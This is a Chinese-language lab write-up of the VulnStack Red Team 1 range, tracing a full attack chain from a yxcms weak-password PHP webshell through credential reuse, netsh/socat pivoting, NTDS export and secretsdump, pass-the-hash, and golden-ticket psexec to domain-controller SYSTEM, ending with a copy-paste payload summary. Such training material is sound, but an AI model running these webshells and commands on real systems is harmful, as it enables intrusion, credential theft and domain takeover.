# 红日1（VulnStack-ATT&CK 红队一）完整渗透复现：从 Web getshell 到黄金票据拿下域控

> 本文为本人在**本地授权靶场**中完成的学习复现记录，所有操作仅针对自建虚拟机环境，请勿用于未授权目标。

| 项目 | 内容 |
| ---- | ---- |
| 靶场名称 | 红日1 / 启元 VulnStack-ATT&CK 红队一（VulnStack-1 系列） |
| 靶场构成 | Kali 攻击机 + Win7 边界机（双网卡）+ Win2008R2 域控 + Win2K3 域成员，共 4 台 VM |
| 攻击机 | Kali Linux 2026.3（`192.168.211.128`，kali/kali），impacket v0.14.0.dev0、Samba smbclient、nmap、socat、krb5-user |
| Web 边界机 | Windows 7 x64，外网口 `192.168.211.131`（VMnet8/NAT），内网口 `192.168.52.143`（VMnet1/host-only） |
| 域控 DC | Windows Server 2008 R2 x64，主机名 `owa`，`192.168.52.138`，域 `god.org`（445/88/389） |
| 域成员 | Windows Server 2003，`192.168.52.141`（445/139） |
| 外网段 | VMnet8/NAT `192.168.211.0/24`（网关 `.2`，DHCP `.128-.254`） |
| 内网段 | VMnet1/host-only `192.168.52.0/24`（标准隔离，Kali 不能直达） |
| Web 服务 | Win7 phpStudy 2016：Apache 2.4.23 + PHP 5.4.45 + MySQL 5.5.53（root/root，库 `newyxcms`，前缀 `yx_`） |
| 靶场 CMS | YxcmsApp 1.2.1，前台 `/yxcms/`，后台 `/yxcms/index.php?r=admin`，默认口令 `admin/123456` |
| 域管凭据 | 本次环境已修改，公开博客脱敏为 `<域管密码>`；镜像官方默认密码为 `hongrisec@2019`，本地复现按实际填写 |
| 域 SID | `S-1-5-21-2952760202-1353902439-2381784089` |
| 核心技术链 | 弱口令后台 → 模板写马 getshell → 内网侦察 → 凭证复用横向 → 多层端口转发 → NTDS 离线导出 → 哈希传递 → 黄金票据 → psexec 远程执行 |
| 复现日期 | 2026-12-03 ~ 2026-12-04 |

---

## 一、漏洞简介

红日1（VulnStack-ATT&CK 红队一）是经典的**外网 Web 入口 → 内网域渗透**综合靶场。靶场在标准隔离下，Kali 只能访问 Win7 边界机的外网口，必须先拿下 Win7 作为跳板，才能进入 `192.168.52.0/24` 内网段攻击域控与 Win2K3。

本次复现走通的完整攻击链如下：

```text
Kali(211.128)
  │  nmap 扫描 / Web 侦察
  ▼
Win7 外网口(211.131)  yxcms 后台弱口令 admin/123456
  │  前台模板新建 shell.php 写一句话木马
  ▼
Win7 本机 SYSTEM（Apache 以 SYSTEM 运行，免提权）
  │  内网侦察 + 明文域管凭证复用（administrator / <域管密码>）
  ├──► Win2K3(52.141)  SMB IPC$ + WMI 远程执行（god\administrator）
  └──► DC(52.138, owa)  SMB/WMI 横向，检查 SYSVOL/GPP
  │
  │  Win7 netsh portproxy(4455→DC:445, 88→DC:88) + Kali socat 本地转发
  ▼
Kali 经 127.0.0.1:445/88 访问 DC
  │  DC 上 ntdsutil IFM 离线导出 ntds.dit + SYSTEM + SECURITY
  ▼
Kali 离线 secretsdump 导出全部域哈希与 krbtgt 密钥
  │  PtH 验证 → ticketer 用 krbtgt 哈希伪造黄金票据 administrator.ccache
  ▼
Kerberos 访问 DC C$（smbclient -k）
  │  impacket-psexec -k 黄金票据远程执行
  ▼
DC SYSTEM（whoami = nt authority\system，hostname = owa）
```

靶场暴露的核心弱点：

1. **Web 后台弱口令**：yxcms 后台默认 `admin/123456`，且前台公告直接泄露后台入口。
2. **CMS 模板可写 PHP**：后台「前台模板 → 管理模板文件」可新建 `.php` 文件，写入即执行。
3. **Web 服务高权限运行**：Apache 以 `NT AUTHORITY\SYSTEM` 运行，getshell 即系统权限，无需提权。
4. **内网凭证复用**：Win7、Win2K3、DC 的 `administrator` 使用同一密码，拿到一台即可横向。
5. **SMB/WMI 远程管理开放**：域管凭证可直接通过 `net use`、WMI 在远程主机执行命令。
6. **NTDS 离线可导出**：域控上可用 `ntdsutil IFM` 导出 `ntds.dit` 与注册表配置单元，离线解密全部域哈希。
7. **krbtgt 哈希可伪造黄金票据**：拿到 `krbtgt` 的 NTLM/AES 密钥后，可离线签发任意域用户的 TGT，DC 无条件信任。
8. **多层转发打通隔离**：利用 Win7 双网卡 + `netsh portproxy` + Kali `socat`，把内网 SMB(445)/Kerberos(88) 映射到 Kali 本地。

---

## 二、环境信息

### 2.1 网络拓扑

```text
                         主机 Windows（VMware Workstation 26.0.1）
              VMnet8(NAT) 192.168.211.1 / 网关 .2
              VMnet1(host-only) 标准隔离，主机不接入 52 段
                                   │
        ┌──────────────────────────┴───────────────────────────┐
        │  外网段 192.168.211.0/24（VMnet8 / NAT）              │
        │                                                      │
   Kali 192.168.211.128 ──────► Win7 外网口 192.168.211.131
        (kali/kali)              （双网卡：VMnet8 + VMnet1）
                                                   │
                                                   │ 内网段 192.168.52.0/24（VMnet1 / host-only）
                                                   │
                            ┌──────────────────────┴───────────────────────┐
                            │                                              │
                   DC 域控 192.168.52.138                          Win2K3 192.168.52.141
                   (owa / god.org / Win2008R2)                    (Metasploitable / Win2003)
                   445 SMB / 88 Kerberos / 389 LDAP               445 / 139 SMB
```

### 2.2 虚拟机与凭据清单

| 角色 | 系统 | IP | 登录凭据 | 备注 |
| ---- | ---- | ---- | ---- | ---- |
| 攻击机 | Kali Linux 2026.3 | `192.168.211.128`（DHCP） | `kali/kali` | 已装 impacket、smbclient、socat、krb5-user |
| 边界机 | Windows 7 x64 | 外网 `192.168.211.131`（静态）；内网 `192.168.52.143`（静态） | `administrator / <域管密码>` | phpStudy 2016，Apache/MySQL 已注册为开机自启服务 |
| 域控 | Windows Server 2008 R2 x64 | `192.168.52.138`（静态） | `administrator / <域管密码>` | 主机名 `owa`，域 `god.org`，3389 默认关闭 |
| 域成员 | Windows Server 2003 | `192.168.52.141`（静态） | `administrator / <域管密码>` | SMB/WMI 可用；vmrun 来宾通道因老 Tools 不兼容 |

> 镜像官方默认域管密码为 `hongrisec@2019`（公开靶场默认值）。本次环境在搭建阶段已统一修改，下文命令中的 `<域管密码>` 请在本地复现时替换为实际密码；若使用未改密的原始镜像，可直接填 `hongrisec@2019`。

### 2.3 Win7 Web 服务与关键路径

| 项目 | 值 |
| ---- | ---- |
| 网站根目录 | `C:\phpStudy\WWW` |
| yxcms 前台 | `http://192.168.211.131/yxcms/` |
| yxcms 后台 | `http://192.168.211.131/yxcms/index.php?r=admin` |
| phpMyAdmin | `http://192.168.211.131/phpMyAdmin/`（root/root） |
| yxcms 数据库配置 | `C:\phpStudy\WWW\yxcms\protected\config.php`（root/root，库 `newyxcms`，前缀 `yx_`） |
| 本次落地 webshell | `C:\phpStudy\WWW\yxcms\protected\apps\default\view\default\shell.php` |
| webshell URL | `http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php` |

### 2.4 攻击机工具与转发架构

- Kali 工具：`nmap`、`curl`、`smbclient`（Samba）、`rpcclient`、`impacket-secretsdump`、`impacket-ticketer`、`impacket-smbclient`、`impacket-psexec`、`socat`、`klist`（krb5-user）。
- 转发链路（Kali 无法直达 52 段，需经 Win7 双网卡）：

```text
Kali 127.0.0.1:445  ──socat──► Win7:211.131:4455 ──portproxy──► DC:52.138:445
Kali 127.0.0.1:88   ──socat──► Win7:211.131:88   ──portproxy──► DC:52.138:88
```

> 之所以用 `4455` 而非直接在 Win7 监听 445：Win7 本机 `lanmanserver` 已占用 445，强行 portproxy 到 445 会与本机 SMB 冲突，表现为 `NT_STATUS_CONNECTION_RESET` / `No answer`。因此 Win7 侧用高位端口 `4455` 转发，Kali 侧再用 socat 把本地 `127.0.0.1:445` 转到 `4455`（impacket 的 `secretsdump.py` 固定连接 445，不支持 `-port`）。

---

## 三、复现步骤

> 操作约定：**Kali 命令**在 Kali 终端执行（`$` 提示符）；**Win7/DC/Win2K3 命令**在对应 Windows 虚拟机的管理员 CMD 执行（`C:\...>` 提示符）。所有命令均可直接复制，`<...>` 为需替换的占位符。

### 阶段 1：外网信息收集（Kali → Win7 外网口）

Kali 查看自身网卡并确认到 Win7 外网口连通：

```bash
ip a
ping -c 2 192.168.211.131
```

对 Win7 外网口做端口与服务扫描（NAT 环境用 `-sT` 全连接扫描，避免 `-sS` 权限/驱动问题）：

```bash
sudo nmap -sT -sV -Pn -T4 --top-ports 1000 192.168.211.131
```

本次扫描结果（关键端口）：

| 端口 | 服务 | 版本/说明 |
| ---- | ---- | ---- |
| 80 | http | Apache 2.4.23 (Win32) OpenSSL/1.0.2j PHP/5.4.45 |
| 135 | msrpc | Windows RPC |
| 139/445 | netbios-ssn / microsoft-ds | SMB，workgroup: GOD |
| 3306 | mysql | MySQL 5.5.53（unauthorized） |
| 5357 | httpapi | Windows Web Services |

Win7 控制台 `ipconfig` 确认双网卡：外网口 `192.168.211.131`（网关 `192.168.211.2`），内网口 `192.168.52.143`（网关 `192.168.52.2`，DNS `192.168.52.138`）。

![阶段1 Kali nmap 端口与服务扫描](/assets/images/hongri1/01-nmap-scan.png)

*图 1：Kali 对 Win7 外网口 `192.168.211.131` 的 nmap 服务扫描，可见 80/135/139/445/3306/5357 等端口与主机名 STU1*

### 阶段 2：Web 侦察与后台入口泄露

Kali 浏览器或 curl 访问 Win7 Web 服务：

```bash
curl -I http://192.168.211.131/
curl -I http://192.168.211.131/yxcms/
curl -I http://192.168.211.131/phpMyAdmin/
```

- 访问 `http://192.168.211.131/` 为 phpStudy 探针页，可确认 Web 根目录 `C:/phpStudy/WWW`、PHP 5.4.45、`safe_mode=Off`、`disable_functions` 为空、`upload_max_filesize=2M`。
- 访问 `http://192.168.211.131/yxcms/` 为 YxcmsApp 1.2.1 前台。
- 访问 `http://192.168.211.131/phpMyAdmin/`，用 `root/root` 可登录，左侧可见 `newyxcms`、`mysql`、`test` 等库。

**后台入口泄露**：yxcms 前台右侧公告直接给出后台地址 `index.php?r=admin`（注意参数是 `r` 不是 `m`），并提示默认口令 `admin/123456`。

浏览器访问：

```text
http://192.168.211.131/yxcms/index.php?r=admin
```

用 `admin / 123456` 登录，右上角当前用户为 `YX`，进入 YxcmsApp 1.2.1 后台。

![阶段2 yxcms 后台环境信息](/assets/images/hongri1/02-yxcms-backend-info.png)

*图 2：yxcms 后台登录后的环境信息页（当前用户 YX，YxcmsApp 1.2.1，Apache 2.4.23 / PHP 5.4.45，站点物理路径 `C:/phpStudy/WWW`）*

### 阶段 3：yxcms 模板写入一句话木马 getshell

**路径**：后台左侧「前台模板」→「管理模板文件」→ 进入 `default` 模板文件列表（均为 `.php`）→ 右上角「新建」。

**关键操作细节**：

1. 文件名输入框右侧固定灰色后缀 `.php`，因此**只填 `shell`，不要带 `.php`**，否则会变成 `shell.php.php`。
2. 内容粘贴初始一句话木马：

```php
<?php @eval($_POST['cmd']); ?>
```

3. 保存后模板列表出现 `shell.php`。其物理路径与 Web URL 为：

```text
物理路径：C:\phpStudy\WWW\yxcms\protected\apps\default\view\default\shell.php
Web URL ：http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php
```

该目录在 phpStudy 下可直接 HTTP 访问；浏览器 GET 访问返回空白属正常（马只处理 POST）。

**Kali 验证执行**（旧 eval 马需用 `system()` 包裹）：

```bash
curl -s -X POST "http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php" \
  --data-urlencode "cmd=system('whoami');"
```

回显：

```text
nt authority\system
```

`hostname` 回显 `stu1`。Apache 以 SYSTEM 运行，**getshell 即 Win7 本机 SYSTEM，无需提权**。

**升级为双模式增强马**（便于直接执行系统命令与蚁剑连接）：在后台编辑 `shell.php`，全选替换为：

```php
<?php
error_reporting(0);
if(isset($_POST['cmd'])){ echo shell_exec($_POST['cmd'].' 2>&1'); }
if(isset($_POST['eval'])){ @eval($_POST['eval']); }
?>
```

保存后，`cmd` 参数直接执行系统命令（不再需要 `system()` 包裹，且 `2>&1` 合并 stderr）；`eval` 参数供蚁剑连接（连接密码参数名填 `eval`）。

```bash
curl -s -X POST "http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php" \
  --data-urlencode 'cmd=whoami'
curl -s -X POST "http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php" \
  --data-urlencode 'cmd=net user'
```

![阶段3 后台新建模板文件](/assets/images/hongri1/03-template-new-file.png)

*图 3：后台「前台模板 → 新增文件」，文件名只填 `shell`（输入框右侧固定灰色 `.php` 后缀）*

![阶段3 shell.php 创建成功](/assets/images/hongri1/04-shell-created.png)

*图 4：模板文件列表末尾出现 `shell.php`（1KB，修改时间 2026/12/03 20:12）*

![阶段3 curl 验证 getshell](/assets/images/hongri1/05-whoami-system.png)

*图 5：Kali 经 webshell 执行 `whoami` 回显 `nt authority\system`，getshell 即 Win7 本机 SYSTEM*

### 阶段 4：Win7 内网信息收集

在 Win7 管理员 CMD（或经 webshell 下发）执行：

```cmd
ipconfig
route print
ping -n 2 192.168.52.138
ping -n 2 192.168.52.141
net localgroup administrators
net user
query user
```

关键结论：

- Win7 内网口 `192.168.52.143`，与 DC `192.168.52.138`、Win2K3 `192.168.52.141` 同段，ping 均 TTL=128、0% 丢包。
- `route print` 存在两条默认路由（外网 `211.2` metric 优先、内网 `52.2`），并有 `192.168.52.0/24` 直连路由走内网口。
- 本地管理员组包含 `Administrator`、`GOD\Domain Admins`、`liukaifeng01`，说明 Win7 已加入 `god.org` 域。
- 本地账户有 `Administrator`、`Guest`、`liukaifeng01`。

![阶段4 Win7 路由表](/assets/images/hongri1/06-win7-route-print.png)

*图 6：经 webshell 执行 `route print`，可见外网 `192.168.211.0/24` 与内网 `192.168.52.0/24` 直连路由，以及两条默认网关（外网 metric 优先、内网 `192.168.52.2`）*

### 阶段 5：明文域管凭证横向 Win2K3 与 DC

#### 5.1 横向 Win2K3（192.168.52.141）

在 Win7 管理员 CMD 建立 SMB IPC$ 会话（域管/本地管理员同密码复用）：

```cmd
net use \\192.168.52.141\IPC$ "<域管密码>" /user:administrator
net use
```

返回「命令成功完成」，`net use` 列表出现 `OK \\192.168.52.141\IPC$`。

访问 Win2K3 共享：

```cmd
dir \\192.168.52.141\C$
dir \\192.168.52.141\ADMIN$
```

`C$` 可见 `Inetpub`、`OllyICE`、`odbg201d`、`oracle`、`mawale`、`Kinglog.txt`、`HistorySvr.txt`、`Netlog.txt` 等；`ADMIN$` 指向 `C:\WINDOWS`，确认是 Windows Server 2003 / IIS6。

**WMI 远程执行并回显**（异步执行，结果重定向到远程文件，再经 SMB 读回）：

```cmd
wmic /node:192.168.52.141 /user:administrator /password:<域管密码> process call create "cmd /c whoami > C:\w.txt"
```

返回 `ReturnValue = 0`、`ProcessId` 后等待 1~2 秒，再读回：

```cmd
type \\192.168.52.141\C$\w.txt
```

回显：

```text
god\administrator
```

证明域管身份在 Win2K3 上远程执行成功。

#### 5.2 横向 DC（192.168.52.138）

同样建立会话并访问共享：

```cmd
net use \\192.168.52.138\IPC$ "<域管密码>" /user:god\administrator
dir \\192.168.52.138\C$
```

`C$` 可见 `ExchangeSetupLogs`、`inetpub`、`PerfLogs`、`Program Files`、`Program Files (x86)`、`redis`、`Users`、`Windows` 等。

DC 上 WMI 远程执行：

```cmd
wmic /node:192.168.52.138 /user:god\administrator /password:<域管密码> process call create "cmd /c whoami > C:\w.txt"
type \\192.168.52.138\C$\w.txt
```

回显同样为 `god\administrator`。

#### 5.3 检查 SYSVOL 与 GPP 凭据

```cmd
dir \\192.168.52.138\SYSVOL
dir \\192.168.52.138\SYSVOL\god.org
dir /s /b \\192.168.52.138\SYSVOL\god.org\Policies\Groups.xml
```

`SYSVOL\god.org` 下有 `Policies`、`scripts`；`scripts` 为空；`Policies` 下仅有两个默认 GPO（Default Domain Policy、Default Domain Controllers Policy），**未找到 `Groups.xml`**，即不存在可解密的 GPP 本地管理员密码。

枚举域账户（DC WMI 重定向后读回）：

```cmd
wmic /node:192.168.52.138 /user:god\administrator /password:<域管密码> process call create "cmd /c net user /domain > C:\u.txt"
type \\192.168.52.138\C$\u.txt
```

域账户包括 `Administrator`、`Guest`、`krbtgt`、`ligang`、`liukaifeng01`（完整哈希在阶段 8 离线导出）。

> 🔒 **配图说明**：本阶段 `net use` / WMI 命令行截图中包含明文域管密码，为避免公开仓库泄露凭据，未放入博客配图；完整过程截图已在本地 `红日1截图归档/raw/` 备份。关键回显见上方代码块：`net use` 显示 `OK \\192.168.52.141\IPC$` 与 `OK \\192.168.52.138\IPC$`，WMI 返回 `ReturnValue = 0`，`type w.txt` 回显 `god\administrator`，SYSVOL 下未找到 `Groups.xml`。

### 阶段 6：多层端口转发，打通 Kali → DC（445/88）

Kali 与标准隔离下无法直达 `192.168.52.0/24`，需要以 Win7 为跳板做两层转发。

#### 6.1 方案选型：chisel 失败，改用 netsh portproxy

曾尝试在 Kali 起 `chisel server --reverse`，Win7 运行 `chisel.exe client R:1080:socks`，但 **chisel 1.12 新版 Go 编译的 Windows 程序不兼容 Win7 SP1**，运行报「不是有效的 Win32 应用程序」（错误 193），故放弃。最终采用 Win7 自带 `netsh interface portproxy` + Kali `socat`。

#### 6.2 Win7 管理员 CMD 配置 portproxy 与防火墙

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4455 connectaddress=192.168.52.138 connectport=445
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=88   connectaddress=192.168.52.138 connectport=88
netsh interface portproxy show all

netsh advfirewall firewall add rule name="dc_smb_4455" dir=in action=allow protocol=TCP localport=4455
netsh advfirewall firewall add rule name="dc_kerberos_88" dir=in action=allow protocol=TCP localport=88
```

`show all` 应看到两条规则：

```text
0.0.0.0:4455 -> 192.168.52.138:445
0.0.0.0:88   -> 192.168.52.138:88
```

> 注意：不要把 Win7 监听端口直接设为 445（与本机 `lanmanserver` 冲突，会导致 `CONNECTION_RESET`），高位端口 `4455` 是已验证可用的方案。

#### 6.3 Kali 本地 socat 转发（impacket 固定连 445）

```bash
sudo nohup socat TCP-LISTEN:445,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:4455 >/tmp/socat.log 2>&1 &
sudo nohup socat TCP-LISTEN:88,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:88   >/tmp/socat88.log 2>&1 &
ss -lntp | grep -E ':445|:88'
```

确认 `127.0.0.1:445`、`127.0.0.1:88` 处于 LISTEN。

#### 6.4 配置 hosts 与连通性验证

```bash
echo "127.0.0.1 owa.god.org owa" | sudo tee -a /etc/hosts
nc -zv 192.168.211.131 4455
smbclient -L //127.0.0.1 -U god/administrator
```

`smbclient` 成功列出 DC 共享 `ADMIN$ / C$ / IPC$ / NETLOGON / SYSVOL`（末尾 SMB1 workgroup 报错无害）。

#### 6.5 跨天恢复：Win7 外网口 DHCP 漂移修复

虚拟机跨天重启后，Win7 外网口曾从静态 `192.168.211.131` 漂移为 DHCP `192.168.211.133`，导致 Kali ping 旧地址 `Host Unreachable`。在 Win7 图形界面「网络连接 → 本地连接 5 → IPv4 属性」重新固定：

```text
IP 地址：192.168.211.131
子网掩码：255.255.255.0
默认网关：192.168.211.2
DNS 服务器：192.168.211.2
```

修复后 `ping 192.168.211.2` 0% 丢包，Kali `nc -zv 192.168.211.131 4455` 恢复 open。

![阶段6 Win7 portproxy 转发规则](/assets/images/hongri1/07-portproxy-4455.png)

*图 7：Win7 管理员 CMD 配置 `portproxy`，`0.0.0.0:4455 → 192.168.52.138:445`，并添加防火墙放行规则 `dc_smb_4455`*

### 阶段 7：域控 NTDS 离线导出（在线导出失败后的兜底）

#### 7.1 在线 secretsdump 失败现象

经 socat 在线连接 DC 执行：

```bash
impacket-secretsdump god/administrator@127.0.0.1
```

可成功导出 DC 本地 SAM 与 LSA Secrets（含机器账户 `GOD\WA$`、dpapi、NL$KM），但 DRSUAPI 段报错：

```text
Something went wrong with the DRSUAPI approach. Try again with -use-vss parameter
```

加 `-use-vss` 后经 smbexec 远程调用 vssadmin，最终报 `Could not get a VSS`，在线路线不可用，转**离线导出**。

#### 7.2 DC 上用 ntdsutil IFM 导出

在 **DC（192.168.52.138）管理员 CMD** 执行：

```cmd
ntdsutil "activate instance ntds" "ifm" "create full C:\ntds" quit quit
```

Win2008R2 的 IFM 产物布局为：

```text
C:\ntds\Active Directory\ntds.dit
C:\ntds\registry\SYSTEM
C:\ntds\registry\SECURITY
```

复制到无空格目录集中存放：

```cmd
mkdir C:\ntds_out
copy /y "C:\ntds\Active Directory\ntds.dit" C:\ntds_out\
copy /y "C:\ntds\registry\SYSTEM" C:\ntds_out\
copy /y "C:\ntds\registry\SECURITY" C:\ntds_out\
dir C:\ntds_out
```

本次文件大小：`ntds.dit` 27,279,360 字节、`SYSTEM` 11,272,192 字节、`SECURITY` 262,144 字节。

#### 7.3 Kali 经 SMB 下载三文件

```bash
mkdir -p ~/ntds && cd ~/ntds
smbclient //127.0.0.1/C$ -U god/administrator
```

进入 smbclient 交互后依次执行：

```text
cd ntds_out
ls
get ntds.dit
get SYSTEM
get SECURITY
exit
ls -lh
```

`ls -lh` 确认三个文件大小与 DC 一致（27M / 11M / 256K）。

![阶段7 DC ntdsutil IFM 离线导出](/assets/images/hongri1/08-ntdsutil-ifm.png)

*图 8：DC 上执行 `ntdsutil "activate instance ntds" "ifm" "create full C:\ntds" quit quit` 导出成功，`dir /s /b C:\ntds` 可见 `Active Directory\ntds.dit` 与 `registry\SYSTEM`、`registry\SECURITY`*

### 阶段 8：离线 secretsdump 导出全部域哈希

在 Kali 执行离线解析（`-ntds` 指定数据库，`-system` 指定 SYSTEM 配置单元，`local` 表示离线模式）：

```bash
cd ~/ntds
impacket-secretsdump -ntds ntds.dit -system SYSTEM local | tee ntds_hashes.txt
```

输出 bootKey（本次为 `0x980de85005a72e9a8d7c401ee3d2363b`）、PEK 解密成功，并导出全部域凭据与 Kerberos keys。关键哈希（**完整值以 `~/ntds/ntds_hashes.txt` 实际输出为准**）：

| 账户 | RID | NTLM 哈希（示例，以导出文件为准） | 说明 |
| ---- | ---- | ---- | ---- |
| `Administrator` | 500 | `4b347305ca184a2871bcf442116e1d` | 域管（NTDS 内为域控认证权威哈希） |
| `Guest` | 501 | `31d6cfe0d16ae931b73c59d7e0c089c0` | 空密码标准哈希 |
| `krbtgt` | 502 | `58e91a5ac358d86513ab224312314061` | 黄金票据核心 |
| `liukaifeng01` | 1000 | `9c6cf81983bd3c8f18bfb779f544813b` | 域用户 |
| `OWA$` | 1104 | （见文件） | DC 机器账户，主机名 owa |
| `STU1$` | 1105 | （见文件） | Win7 机器账户 |
| `dev` / `god\ligang` / `DEV1$` / `ROOT-TVI862UBEH$` | — | （见文件） | 其他域用户/机器账户 |

`krbtgt` 的 Kerberos keys（用于黄金票据加密）：

```text
aes256-cts-hmac-sha1-96 : a780c2c18b3287e3448562a36dccb2d57d11fd398b55ce2cd9b128308cef74df
aes128-cts-hmac-sha1-96 : （见 ntds_hashes.txt）
des-cbc-md5             : 8cc1019b7ccd1314061
```

![阶段8 离线 secretsdump 导出域哈希](/assets/images/hongri1/09-secretsdump-hashes.png)

*图 9：Kali 离线解析 `ntds.dit + SYSTEM`，导出全部域账户 NTLM 哈希与 Kerberos keys（完整值以 `~/ntds/ntds_hashes.txt` 实际输出为准）*

### 阶段 9：哈希传递（PtH）与黄金票据伪造

#### 9.1 PtH 验证（系统 smbclient 成功）

impacket 的 `impacket-smbclient` 用 NTLM 哈希经多层转发时出现 `STATUS_LOGON_FAILURE`（工具与转发链路兼容问题，非凭据错误）。改用 Samba 原生 `smbclient --pw-nt-hash`：

```bash
NT=$(grep -E '^Administrator:500' ntds_hashes.txt | cut -d: -f4)
smbclient -L //127.0.0.1 -U "god/administrator%$NT" --pw-nt-hash
```

成功列出 DC 共享，证明 **PtH（哈希传递）** 可行：无需明文密码，仅凭 NTLM 哈希即可通过 SMB 认证。

#### 9.2 获取域 SID

```bash
rpcclient -U 'god/administrator' 127.0.0.1 -c 'lsaquery'
```

交互输入密码后得到：

```text
Domain Name: GOD
Domain Sid: S-1-5-21-2952760202-1353902439-2381784089
```

#### 9.3 用 krbtgt 哈希伪造黄金票据

> **新版 impacket 参数踩坑**：该 dev 版 `impacket-ticketer` 的位置参数 `target` 是**新票据的用户名**（不是输出文件名）；`-user` 仅在 `-request` 模式生效；输出文件自动追加 `.ccache` 后缀。旧参数 `-sid`/`-hash` 已报错，应使用 `-domain-sid`/`-nthash`。

正确命令（在 `~/ntds` 目录）：

```bash
cd ~/ntds
impacket-ticketer -domain god.org \
  -domain-sid S-1-5-21-2952760202-1353902439-2381784089 \
  -nthash 58e91a5ac358d86513ab224312314061 \
  -user-id 500 administrator
```

生成 `administrator.ccache`（约 1292 字节）。验证票据：

```bash
klist -c administrator.ccache
```

预期：

```text
Ticket cache: FILE:administrator.ccache
Default principal: administrator@GOD.ORG
Service principal: krbtgt/GOD.ORG@GOD.ORG
Valid starting       Expires
12/04/2026 06:44:08  12/01/2036 06:44:08
```

#### 9.4 用黄金票据 Kerberos 访问 DC 共享

`impacket-smbclient` 不支持 `-ccache` 参数，靠环境变量 `KRB5CCNAME` 指定票据：

```bash
export KRB5CCNAME=/home/kali/ntds/administrator.ccache
impacket-smbclient -k -no-pass -dc-ip 127.0.0.1 god.org/administrator@owa.god.org
```

进入 `#` 交互提示符后，**先选择共享再列目录**（直接 `ls` 会报 `No share selected`）：

```text
shares
use C$
ls
exit
```

`shares` 列出 `ADMIN$ / C$ / IPC$ / NETLOGON / SYSVOL`；`use C$` 后 `ls` 可见 DC C 盘根目录，包括昨晚导出的 `ntds_out`、WMI 回显文件 `w.txt`/`u.txt`、`ExchangeSetupLogs`、`redis`、`inetpub`、`Windows`、`Users` 等。至此**黄金票据在线验证闭环**：DC 完全信任这张伪造的 `administrator@GOD.ORG` TGT。

![阶段9 PtH 哈希传递成功](/assets/images/hongri1/10-pth-smbclient.png)

*图 10：`smbclient --pw-nt-hash` 用 Administrator NTLM 哈希通过 PtH 认证，成功列出 DC 的 `ADMIN$/C$/IPC$/NETLOGON/SYSVOL` 共享*

![阶段9 黄金票据 klist 验证](/assets/images/hongri1/11-golden-klist.png)

*图 11：`klist -c administrator.ccache` 显示 `Default principal: administrator@GOD.ORG`、服务票据为 `krbtgt/GOD.ORG@GOD.ORG`；`impacket-smbclient -k` 无报错进入 `#` 交互提示符*

![阶段9 Kerberos 访问 DC C$](/assets/images/hongri1/12-smbclient-k-c.png)

*图 12：`shares` 列出共享，`use C$` 后 `ls` 读到 DC C 盘根目录（`ntds_out`、`w.txt`、`u.txt`、`ExchangeSetupLogs`、`redis`、`inetpub` 等）*

### 阶段 10：黄金票据 psexec 远程执行，拿下 DC SYSTEM

当前 shell 仍保留 `KRB5CCNAME`，socat 445/88 后台运行。执行：

```bash
impacket-psexec -k -no-pass -dc-ip 127.0.0.1 god.org/administrator@owa.god.org
```

预期过程（走 445 SMB 命名管道，无需 135 端口）：

```text
[*] Requesting shares on owa.god.org.....
[*] Found writable share ADMIN$
[*] Uploading file dJZdFiUg.exe
[*] Opening SVCManager on owa.god.org.....
[*] Creating service Iwhw.....
[*] Starting service Iwhw.....
[!] Press help for extra shell commands
Microsoft Windows [版本 6.1.7601]
C:\Windows\system32>
```

进入 DC 交互式 CMD 后验证身份：

```text
whoami
hostname
```

预期回显：

```text
nt authority\system
owa
```

`whoami = nt authority\system` 即 DC 本地 SYSTEM（域控上为最高权限），`hostname = owa` 确认目标是域控。输入 `exit` 退出，impacket 会自动停止并删除临时服务、删除上传的 exe，清理干净。

> 开头的 `Decoding error detected ... chcp.com ... -codec` 为**无害编码警告**：中文 Win2008R2 的 CMD 输出 GBK，impacket 默认按 UTF-8 解码版权字符失败，英文命令回显不受影响。如需消除可在 psexec 命令加 `-codec gb2312`，或进入 shell 后先执行 `chcp 65001`。

![阶段10 黄金票据 psexec 拿下 DC SYSTEM](/assets/images/hongri1/13-psexec-system.png)

*图 13：`impacket-psexec -k` 经黄金票据在 DC 上传服务程序、创建并启动服务，进入 CMD 后 `whoami` 回显 `nt authority\system`、`hostname` 回显 `owa`；`exit` 后自动停止并删除服务与临时文件*

---

## 四、Payload（全链可复制命令汇总）

### 4.1 Web getshell（Kali → Win7）

```bash
# 验证一句话马（旧 eval 马）
curl -s -X POST "http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php" \
  --data-urlencode "cmd=system('whoami');"

# 双模式马（cmd 直接执行系统命令）
curl -s -X POST "http://192.168.211.131/yxcms/protected/apps/default/view/default/shell.php" \
  --data-urlencode 'cmd=whoami'
```

双模式马源码（后台模板编辑器内保存）：

```php
<?php
error_reporting(0);
if(isset($_POST['cmd'])){ echo shell_exec($_POST['cmd'].' 2>&1'); }
if(isset($_POST['eval'])){ @eval($_POST['eval']); }
?>
```

### 4.2 Win7 跳板横向（Win7 管理员 CMD）

```cmd
:: SMB 会话
net use \\192.168.52.141\IPC$ "<域管密码>" /user:administrator
net use \\192.168.52.138\IPC$ "<域管密码>" /user:god\administrator

:: WMI 远程执行 + 结果重定向到文件
wmic /node:192.168.52.141 /user:administrator /password:<域管密码> process call create "cmd /c whoami > C:\w.txt"
wmic /node:192.168.52.138 /user:god\administrator /password:<域管密码> process call create "cmd /c whoami > C:\w.txt"

:: SMB 读回结果
type \\192.168.52.141\C$\w.txt
type \\192.168.52.138\C$\w.txt
```

### 4.3 端口转发（Win7 CMD + Kali）

```cmd
:: Win7 管理员 CMD
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4455 connectaddress=192.168.52.138 connectport=445
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=88   connectaddress=192.168.52.138 connectport=88
netsh advfirewall firewall add rule name="dc_smb_4455" dir=in action=allow protocol=TCP localport=4455
netsh advfirewall firewall add rule name="dc_kerberos_88" dir=in action=allow protocol=TCP localport=88
```

```bash
# Kali
